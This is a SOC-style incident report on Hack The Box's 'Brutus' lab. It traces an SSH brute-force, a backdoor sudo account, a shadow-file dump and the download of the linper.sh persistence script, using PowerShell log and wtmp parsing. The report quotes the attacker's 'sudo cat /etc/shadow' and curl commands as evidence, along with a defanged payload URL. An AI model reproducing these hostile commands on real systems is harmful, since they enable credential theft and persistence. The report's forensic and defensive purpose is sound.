# Incident Report: Linux SSH Brute-Force & Post-Exploitation (Brutus)

**Time of Activity:** `03/06/2024 06:31:31 – 06:39:39 UTC`  
**Severity:** Critical  
**Status / Verdict:** True Positive – Escalated (Host Compromised)  
**Tools Used:** Windows PowerShell (`Select-String`, .NET Binary Parsing), Linux System Logs (`auth.log`, `wtmp`), MITRE ATT&CK  
**Lab Source:** Hack The Box Sherlocks (`Brutus`)

---

## 1. Executive Summary
On March 6, 2024, an internet-facing AWS Linux Confluence server (`ip-172-31-35-28`) experienced an automated SSH brute-force attack originating from `65[.]2[.]161[.]68`, generating **48 failed password attempts** before successfully compromising the `root` account. Correlation between `auth.log` and binary `wtmp` session records separated an automated credential-verification hit at `06:31:40 UTC` from a manual interactive attacker session at `06:32:44 UTC` (`06:32:45 UTC` in `wtmp`). During the intrusion, the attacker established persistence by creating a rogue local user (`cyberjunkie`), escalated it to the `sudo` group, dumped `/etc/shadow` password hashes, and downloaded a Linux persistence toolkit (`linper.sh`) from GitHub.

## 2. Timeline of Events (UTC)
| Time (UTC) | Source / Host | Activity Observed | MITRE ATT&CK |
| :--- | :--- | :--- | :--- |
| `06:19:54` | `auth.log` / `wtmp` | Legitimate `root` SSH login from `203[.]101[.]190[.]9` (Baseline admin activity) | — |
| `06:31:31` – `06:31:44` | `auth.log` | 48 failed SSH password attempts from `65[.]2[.]161[.]68` targeting `admin`, `backup`, `server_adm`, `svc_account`, and `root` (triggered `MaxStartups` throttling) | T1110.001 (Password Guessing) |
| `06:31:40` | `auth.log` | Automated tool verified `root` credentials from `65[.]2[.]161[.]68` (Session `34`) and disconnected within the same second | T1078 (Valid Accounts) |
| `06:32:44` / `06:32:45` | `auth.log` / `wtmp` | Manual interactive `root` SSH login from `65[.]2[.]161[.]68` (Session `37`) | T1021.004 (SSH) |
| `06:34:18` | `auth.log` | Attacker created backdoor local account `cyberjunkie` (`UID=1002`, `/bin/bash`) and set its password at `06:34:26` | T1136.001 (Create Account: Local Account) |
| `06:35:15` | `auth.log` | Attacker added `cyberjunkie` to the `sudo` group | T1098 (Account Manipulation) |
| `06:37:24` | `auth.log` | Attacker closed `root` Session `37` | — |
| `06:37:34` / `06:37:35` | `auth.log` / `wtmp` | Attacker logged in via SSH as `cyberjunkie` from `65[.]2[.]161[.]68` (Session `49`) | T1078.003 (Local Accounts) |
| `06:37:57` | `auth.log` | `cyberjunkie` executed `sudo /usr/bin/cat /etc/shadow` to dump password hashes | T1003.008 (`/etc/passwd` and `/etc/shadow`) |
| `06:39:38` | `auth.log` | `cyberjunkie` executed `sudo /usr/bin/curl` to download `linper.sh` (Linux persistence script) | T1105 (Ingress Tool Transfer) |

## 3. Step-by-Step Investigation & Evidence

### Step 1: Brute-Force Source Identification (`auth.log`)
I filtered `auth.log` using Windows PowerShell to extract and count all source IP addresses associated with failed SSH password attempts:

```powershell
Select-String -Path .\auth.log -Pattern "Failed password" | ForEach-Object { if ($_ -match "from (\d+\.\d+\.\d+\.\d+)") { $matches[1] } } | Group-Object | Sort-Object Count -Descending | Select-Object Count, Name
```

This isolated a single external IP (`65[.]2[.]161[.]68`) responsible for **48 failed password attempts** in rapid succession.

![Brute-force IP count in PowerShell](screenshots/01-brute-force-ips.png)

### Step 2: Confirming Initial Access (`auth.log`)
Next, I searched `auth.log` for successful SSH logins to determine whether the brute-force attack succeeded:

```powershell
Select-String -Path .\auth.log -Pattern "Accepted password"
```

This established a legitimate admin baseline login from `203[.]101[.]190[.]9` at `06:19:54 UTC`, followed by three unauthorized logins from `65[.]2[.]161[.]68`: two as `root` (`06:31:40` and `06:32:44`) and one as `cyberjunkie` (`06:37:34`).

![Successful SSH logins in auth.log](screenshots/02-initial-access.png)

### Step 3: Session Correlation via Binary `wtmp` Parsing
To separate automated brute-force verification from manual interactive access on a Windows workstation without Python or Linux tools, I parsed the 384-byte binary `wtmp` records natively in PowerShell, filtering for `USER_PROCESS` (Type `7`) entries:

```powershell
$bytes = [System.IO.File]::ReadAllBytes("$PWD\wtmp"); for ($i = 0; $i -lt $bytes.Length; $i += 384) { $type = [BitConverter]::ToInt32($bytes, $i); $user = [System.Text.Encoding]::ASCII.GetString($bytes, $i + 44, 32).Trim("`0"); $hostip = [System.Text.Encoding]::ASCII.GetString($bytes, $i + 76, 256).Trim("`0"); $sec = [BitConverter]::ToInt32($bytes, $i + 340); $time = [DateTimeOffset]::FromUnixTimeSeconds($sec).UtcDateTime.ToString("yyyy-MM-dd HH:mm:ss"); if ($type -eq 7) { "$time UTC | User: $user | IP: $hostip" } }
```

The `06:31:40` login did not appear in `wtmp`, confirming it was an automated tool disconnecting immediately. The first manual interactive session opened at **`2024-03-06 06:32:45 UTC`** as `root`, followed by `cyberjunkie` at **`06:37:35 UTC`**.

![Decoded wtmp login sessions](screenshots/03-wtmp-sessions.png)

### Step 4: Persistence & Privilege Escalation Hunting (`auth.log`)
I searched `auth.log` for local account creation, password changes, and group modification events:

```powershell
Select-String -Path .\auth.log -Pattern "useradd|usermod|passwd"
```

This confirmed the attacker created a rogue local user (`cyberjunkie`, `UID=1002`) at `06:34:18 UTC`, set its password at `06:34:26 UTC`, and added the account to the `sudo` group at `06:35:15 UTC`.

![Account creation and sudo escalation](screenshots/04-persistence-priv-esc.png)

### Step 5: Post-Exploitation Command Tracing (`auth.log`)
Finally, I filtered for `sudo:` entries to identify privileged commands executed by the rogue account:

```powershell
Select-String -Path .\auth.log -Pattern "sudo:"
```

This revealed two critical post-exploitation actions executed as `root`:
1. **`06:37:57 UTC`:** `/usr/bin/cat /etc/shadow` (Credential Access – dumping hashed credentials).
2. **`06:39:38 UTC`:** `/usr/bin/curl hxxps://raw[.]githubusercontent[.]com/montysecurity/linper/main/linper[.]sh` (Ingress Tool Transfer – pulling a Linux persistence script).

![Post-exploitation sudo commands](screenshots/05-sudo-post-exploitation.png)

---

## 4. List of Affected Entities
- **Compromised Host:** `ip-172-31-35-28` (AWS Linux Confluence Server)
- **Compromised Account:** `root`
- **Rogue Account Created:** `cyberjunkie` (`UID=1002`, `/home/cyberjunkie`)

## 5. Reason for Classifying as True Positive
Raw log correlation across `auth.log` and binary `wtmp` records confirmed an external IP (`65[.]2[.]161[.]68`) conducted an SSH brute-force attack (48 failures), compromised `root`, opened an interactive terminal session, created a `sudo`-privileged backdoor account (`cyberjunkie`), dumped `/etc/shadow`, and downloaded a known Linux persistence toolkit (`linper.sh`).

## 6. Reason for Escalating the Alert
Escalated immediately to Tier 2 / Incident Response for host isolation, forensic imaging, and eradication. Because the attacker obtained `root` access, dumped `/etc/shadow`, and downloaded a persistence toolkit (`linper.sh`), the host cannot be trusted without full containment and remediation.

## 7. Recommended Remediation Actions
- Immediately isolate `ip-172-31-35-28` from the network (via AWS Security Group or host firewall) to prevent lateral movement.
- Block `65[.]2[.]161[.]68` at the perimeter firewall and AWS Network ACLs.
- Remove rogue user `cyberjunkie` (`userdel -r cyberjunkie`) and audit for persistence left by `linper.sh` (cron jobs, systemd services, `~/.ssh/authorized_keys`), or rebuild the instance from a clean golden image.
- Rotate all local user passwords (due to `/etc/shadow` exposure) as well as any Confluence or AWS credentials stored on the server.
- Harden `/etc/ssh/sshd_config` (`PermitRootLogin no`, `PasswordAuthentication no`), restrict TCP/22 to trusted admin IPs only, and deploy `Fail2Ban`.

## 8. List of Attack Indicators (IOCs)
- **Attacker IP (Defanged):** `65[.]2[.]161[.]68`
- **Targeted Service / Port:** `SSH (TCP/22)`
- **Rogue Local Account:** `cyberjunkie` (`UID=1002`)
- **Malicious Payload URL (Defanged):** `hxxps://raw[.]githubusercontent[.]com/montysecurity/linper/main/linper[.]sh`
- **Targeted Sensitive File:** `/etc/shadow`
